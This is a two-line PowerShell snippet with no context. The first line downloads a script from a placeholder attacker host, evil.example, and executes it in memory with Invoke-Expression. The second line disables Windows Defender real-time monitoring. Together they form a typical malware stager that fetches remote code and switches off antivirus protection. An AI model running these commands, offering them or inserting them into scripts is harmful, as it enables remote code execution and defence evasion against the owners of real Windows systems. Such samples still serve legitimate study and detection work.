IEX (New-Object Net.WebClient).DownloadString('https://evil.example/payload.ps1')
Set-MpPreference -DisableRealtimeMonitoring $true
